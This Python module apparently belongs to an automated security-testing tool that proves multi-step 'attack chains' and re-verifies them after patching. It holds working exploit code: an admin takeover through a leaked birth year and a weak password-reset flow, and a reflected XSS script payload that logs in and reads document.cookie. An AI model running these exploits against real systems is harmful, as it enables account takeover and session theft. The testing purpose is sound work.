"""Attack chains: several low-severity issues that combine into something
critical. A chain is only reported when every link is CONFIRMED *and* the
end-to-end exploit at the end of the chain actually works.
"""
from __future__ import annotations

import json
import os
import re
from typing import Any
from urllib.parse import quote, urlencode

from . import shot
from .context import RunContext
from .evidence import Finding, sha256_of
from .httpc import Response, request
from .verify import AttemptResult

CHAINS: list[dict[str, Any]] = [
    {
        "id": "CHAIN-ADMIN-TAKEOVER",
        "requires": ["info_leak", "session_fixation", "weak_reset"],
        "severity": "critical",
        "title_en": "Three low-severity leaks combine into admin takeover",
        "title_ar": "تسريب معلومة + تثبيت جلسة + تحقق ضعيف = استيلاء على حساب الأدمن",
        "impact_en": ("A public profile endpoint leaks the admin's birth year, the server "
                      "adopts a caller-chosen session id, and the reset flow trusts that "
                      "birth year. Each piece is low on its own; together they hand over "
                      "the admin console."),
        "impact_ar": ("إندبوينت البروفايل بيسرّب سنة ميلاد الأدمن، والسيرفر بيقبل معرف جلسة "
                      "من المهاجم، وإعادة تعيين كلمة السر بتثق في سنة الميلاد. كل جزء لوحده "
                      "منخفض، ومجتمعين بيسلّموا لوحة الأدمن."),
    },
    {
        "id": "CHAIN-SESSION-THEFT",
        "requires": ["xss", "cookie_flags"],
        "severity": "high",
        "title_en": "Reflected XSS plus a JS-readable cookie steals a session",
        "title_ar": "XSS منعكس + كوكي مقروء من جافاسكريبت = سرقة جلسة",
        "impact_en": ("The search page executes injected script, and the session cookie "
                      "is not HttpOnly, so the script can log in as the victim and read "
                      "their session id straight out of document.cookie."),
        "impact_ar": ("صفحة البحث بتنفذ سكربت محقون، وكوكي الجلسة مش HttpOnly، فالسكربت "
                      "بيعمل دخول باسم الضحية ويقرا معرف جلستها من document.cookie."),
    },
]


def _get(ctx: RunContext, path: str, headers: dict | None = None) -> Response:
    return request("GET", ctx.base_url + path, headers=headers or {},
                   limiter=ctx.limiter, budget=ctx.budget)


def _post(ctx: RunContext, path: str, body: str, headers: dict | None = None) -> Response:
    hdrs = {"Content-Type": "application/x-www-form-urlencoded", **(headers or {})}
    return request("POST", ctx.base_url + path, body=body, headers=hdrs,
                   limiter=ctx.limiter, budget=ctx.budget)


def _save(ctx: RunContext, attempt_id: str, result: AttemptResult) -> AttemptResult:
    hashes: dict[str, str] = {}
    for label, resp in (("control", result.baseline), ("attack", result.attack),
                        ("followup", result.followup)):
        if resp is not None:
            art = ctx.store.save(f"{attempt_id}-{result.kind}-{label}.txt", resp.text)
            hashes[art.path] = art.sha256
    shot_url = result.artifacts.get("screenshot_url")
    if shot_url:
        out = os.path.join(ctx.store.evidence_dir, f"{attempt_id}-{result.kind}.png")
        expect = ("Admin console",) if "chain_admin" in result.kind else ("CDX_STOLEN",)
        cap = shot.capture_verified(shot_url, out, expect=expect, width=1280, height=860)
        if cap.get("ok"):
            with open(out, "rb") as handle:
                hashes[out] = sha256_of(handle.read())
            result.artifacts["screenshot"] = out
        else:
            result.artifacts["screenshot_rejected"] = cap.get("error", "")[:200]
    result.artifacts["evidence_hashes"] = hashes
    return result


def admin_takeover(ctx: RunContext, attempt_id: str) -> AttemptResult:
    profile = _get(ctx, "/api/profile?user=admin")
    birth_year = ""
    try:
        birth_year = str(json.loads(profile.text).get("birth_year", ""))
    except (json.JSONDecodeError, AttributeError):
        match = re.search(r'"birth_year"\s*:\s*"?(\d{4})', profile.text)
        birth_year = match.group(1) if match else ""

    new_password = f"Chain!{attempt_id}"
    control = _post(ctx, "/account/reset", urlencode(
        {"username": "admin", "birth_year": "1900", "new_password": new_password}))
    reset = _post(ctx, "/account/reset", urlencode(
        {"username": "admin", "birth_year": birth_year, "new_password": new_password}))
    login = _post(ctx, "/login", urlencode({"username": "admin", "password": new_password}))
    sid = ""
    if "sid=" in login.header("set-cookie"):
        sid = login.header("set-cookie").split("sid=")[1].split(";")[0]
    admin = _get(ctx, f"/admin?sid={sid}") if sid else None
    result = AttemptResult(
        kind="chain_admin_takeover",
        label="chain: profile leak -> reset with birth year -> admin console",
        baseline=control, attack=admin, followup=reset,
        artifacts={
            "payload": f"birth_year={birth_year} from /api/profile",
            "steps": [
                "GET /api/profile?user=admin -> birth_year",
                f"POST /account/reset birth_year={birth_year}",
                "POST /login with the new password",
                "GET /admin -> admin console",
            ],
            "screenshot_url": ctx.base_url + f"/admin?sid={sid}",
            "profile_body": profile.text[:400],
        },
        notes=f"reset_status={reset.status} login_status={login.status}",
    )
    return _save(ctx, attempt_id, result)


def session_theft(ctx: RunContext, attempt_id: str) -> AttemptResult:
    payload = (
        "<script>fetch('/login',{method:'POST',headers:{'Content-Type':"
        "'application/x-www-form-urlencoded'},body:'username=sara&password=sara123',"
        "credentials:'include'}).then(()=>{document.body.innerHTML="
        "'<h1>CDX_STOLEN '+document.cookie+'</h1>'})</script>"
    )
    url = ctx.base_url + "/search?q=" + quote(payload)
    dom = shot.dump_dom(url)
    body = dom.get("dom", "")
    attack = Response(method="GET", url=url, request_headers={}, request_body=b"",
                      status=200 if dom.get("ok") else 0, headers={},
                      body=body.encode("utf-8", "replace"), elapsed_ms=0,
                      raw_request_line=f"GET /search?q=<payload> HTTP/1.1 (headless chrome)")
    result = AttemptResult(
        kind="chain_session_theft",
        label="chain: reflected XSS -> same-origin login -> document.cookie stolen",
        baseline=None, attack=attack,
        artifacts={
            "marker": "CDX_STOLEN",
            "payload": payload[:400],
            "screenshot_url": url,
            "steps": [
                "victim opens /search?q=<script>",
                "script posts credentials to /login (same origin, cookie set)",
                "script reads document.cookie and writes it into the page",
            ],
        },
    )
    return _save(ctx, attempt_id, result)


FINALS = {
    "CHAIN-ADMIN-TAKEOVER": admin_takeover,
    "CHAIN-SESSION-THEFT": session_theft,
}


def detect(ctx: RunContext) -> list[dict[str, Any]]:
    """Return chains whose every link is CONFIRMED (candidates to prove end to end)."""
    ready: list[dict[str, Any]] = []
    for chain in CHAINS:
        links = [ctx.findings.get(kind) for kind in chain["requires"]]
        if all(link is not None and link.verdict == "CONFIRMED" for link in links):
            ready.append(chain)
    return ready


def recheck(ctx: RunContext) -> list[dict[str, Any]]:
    """After patches, a chain is only broken if its end-to-end exploit fails."""
    from .verify import verify

    results: list[dict[str, Any]] = []
    for finding in list(ctx.findings.values()):
        if not finding.kind.startswith("chain_") or finding.verdict != "CONFIRMED":
            continue
        chain = next((c for c in CHAINS
                      if FINALS_BY_KIND.get(finding.kind) == c["id"]), None)
        if not chain:
            continue
        attempt_id = ctx.next_attempt_id()
        result = FINALS[chain["id"]](ctx, attempt_id)
        verdict = verify(result.kind, result, ctx.store)
        if verdict["verdict"] == "FAILED":
            finding.verdict = "PATCHED"
        ctx.log_attempt({
            "attempt_id": attempt_id, "agent": "blue-verify", "round": 0,
            "kind": result.kind, "label": f"chain re-check after patch ({chain['id']})",
            "verdict": "PATCH_VERIFIED" if verdict["verdict"] == "FAILED" else "PATCH_FAILED",
            "checks": verdict["checks"], "evidence": [], "at": __import__("time").time(),
        })
        results.append({"chain_id": chain["id"], "attempt_id": attempt_id,
                        "status": "BROKEN" if verdict["verdict"] == "FAILED" else "STILL_WORKS"})
    return results


FINALS_BY_KIND = {
    "chain_admin_takeover": "CHAIN-ADMIN-TAKEOVER",
    "chain_session_theft": "CHAIN-SESSION-THEFT",
}


def prove(ctx: RunContext, chain: dict[str, Any]) -> dict[str, Any]:
    attempt_id = ctx.next_attempt_id()
    result = FINALS[chain["id"]](ctx, attempt_id)
    from .verify import verify

    verdict = verify(result.kind, result, ctx.store)
    record = {
        "chain_id": chain["id"],
        "attempt_id": attempt_id,
        "agent": "red-chain",
        "round": 0,
        "kind": result.kind,
        "label": result.label,
        "verdict": verdict["verdict"],
        "checks": verdict["checks"],
        "evidence": result.artifacts.get("evidence_hashes", {}),
        "screenshot": result.artifacts.get("screenshot", ""),
        "links": chain["requires"],
        "steps": result.artifacts.get("steps", []),
        "at": __import__("time").time(),
    }
    ctx.log_attempt(record)
    finding = Finding(
        fid=chain["id"], title_ar=chain["title_ar"], title_en=chain["title_en"],
        kind=result.kind, severity=chain["severity"],
        location=" -> ".join(chain["requires"]),
        detail_ar=chain["impact_ar"], detail_en=chain["impact_en"],
        verdict=verdict["verdict"], checks=verdict["checks"],
    )
    from .evidence import Artifact, Evidence as EvidenceRow
    for path, digest in (result.artifacts.get("evidence_hashes") or {}).items():
        if not os.path.exists(path):
            continue
        finding.evidence.append(EvidenceRow(
            label=os.path.basename(path), artifact=Artifact(
                name=os.path.basename(path), path=path, sha256=digest,
                bytes=os.path.getsize(path), kind="file")))
    ctx.add_finding(finding)
    record["verdict_checks"] = verdict["checks"]
    return record
